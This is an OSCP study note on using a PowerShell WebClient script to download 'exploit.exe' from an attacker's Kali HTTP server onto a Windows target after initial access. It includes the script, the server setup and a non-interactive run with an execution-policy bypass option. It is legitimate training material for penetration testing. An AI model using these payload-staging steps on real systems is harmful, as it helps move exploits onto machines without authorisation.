---
title: "Powershell Transfers — OSCP Study Summary"
clip: pwk-080
tags:
  - oscp/pwk-video
  - oscp/powershell-transfers
---
# Powershell Transfers — OSCP Study Summary

[← VBScript Transfers](079%20-%20VBScript%20Transfers%20%E2%80%94%20OSCP%20Study%20Summary.md) · [↑ Summary index](README.md) · [Docs home](../README.md) · [Privilege Escalation →](081%20-%20Privilege%20Escalation%20%E2%80%94%20Enumeration%20and%20Approach.md)

**Search tags:** #oscp/clip/pwk-080 #oscp/bok/information-gathering/active #oscp/powershell-transfers

## Contents

- [Summary](#summary)
- [Interpretation](#interpretation)
- [Exam workflow](#exam-workflow)
- [Commands](#commands)
- [References](#references)

## Summary

- If PowerShell is installed and allowed, a short script can download a file over HTTP without interactive prompts, which suits a basic redirected Windows shell.
- The lesson writes `wget.ps1`, calls `.NET` `WebClient.DownloadFile`, runs the script non-interactively, and checks for `new-exploit.exe`.
- `WebClient` is a legacy API that Microsoft marks obsolete for new development; use this as supporting lab knowledge, not a preferred current method. Confirm script/policy rules and verify the file before use.
- File transfer is not a standalone OSCP BOK objective; this is a supporting post-foothold technique.

## Interpretation

- The URL is the remote source and the second value is the local filename; the example writes to the current working directory.
- `-NonInteractive`, `-NoProfile`, and `-File` make execution more predictable in a limited shell. `-ExecutionPolicy Bypass` is only a process-level option and does not override Group Policy or authorize script use.
- A completed PowerShell process or a file listing proves the script ran/wrote a file, not that contents are correct. Compare size/hash before relying on it.

## Exam workflow

1. Confirm PowerShell is present and permitted, and identify a reachable authorized HTTP server and exact file.
2. Create `wget.ps1` with the URL, destination filename, and `DownloadFile` call; use the current target directory intentionally.
3. Run the script non-interactively from the limited shell. Use an execution-policy option only if the lab rules permit it and the effective policy allows it.
4. Check the returned status and `dir new-exploit.exe`; compare its expected size/hash before using the file.
5. If it fails, check PowerShell availability/policy, URL reachability, server path, and destination permissions.

## Commands
**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

Create `wget.ps1` on the authorized Windows lab target:

```powershell
$webclient = New-Object System.Net.WebClient
$url = "http://192.0.2.10:8000/exploit.exe"
$file = "new-exploit.exe"
$webclient.DownloadFile($url, $file)
```

Serve the approved file from Kali in a separate terminal, then run on Windows:

```bash
mkdir -p /tmp/http-root
cp ./exploit.exe /tmp/http-root/
python3 -m http.server 8000 --directory /tmp/http-root
```

```cmd
powershell.exe -NoLogo -NonInteractive -NoProfile -File wget.ps1
dir new-exploit.exe
```

The IP, port, and filenames are documentation/lab values; replace them with authorized values. The video also uses `-ExecutionPolicy Bypass`; do not add it unless allowed by the environment and current exam rules. Microsoft marks `WebClient` obsolete for new development.


## References

- [OffSec BOK](https://help.offsec.com/hc/en-us/articles/38543335188756-OSCP-Body-of-knowledge)
- [Exam Guide](https://help.offsec.com/hc/en-us/articles/360040165632-OSCP-Exam-Guide)
- [Microsoft `WebClient.DownloadFile` reference](https://learn.microsoft.com/en-us/dotnet/api/system.net.webclient.downloadfile?view=net-7.0)
- [Microsoft `Invoke-WebRequest`](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.utility/invoke-webrequest)
- [Current OSCP+ Exam Guide](https://help.offsec.com/hc/en-us/articles/360040165632-OSCP-Exam-Guide)

[← VBScript Transfers](079%20-%20VBScript%20Transfers%20%E2%80%94%20OSCP%20Study%20Summary.md) · [↑ Summary index](README.md) · [Docs home](../README.md) · [Privilege Escalation →](081%20-%20Privilege%20Escalation%20%E2%80%94%20Enumeration%20and%20Approach.md)
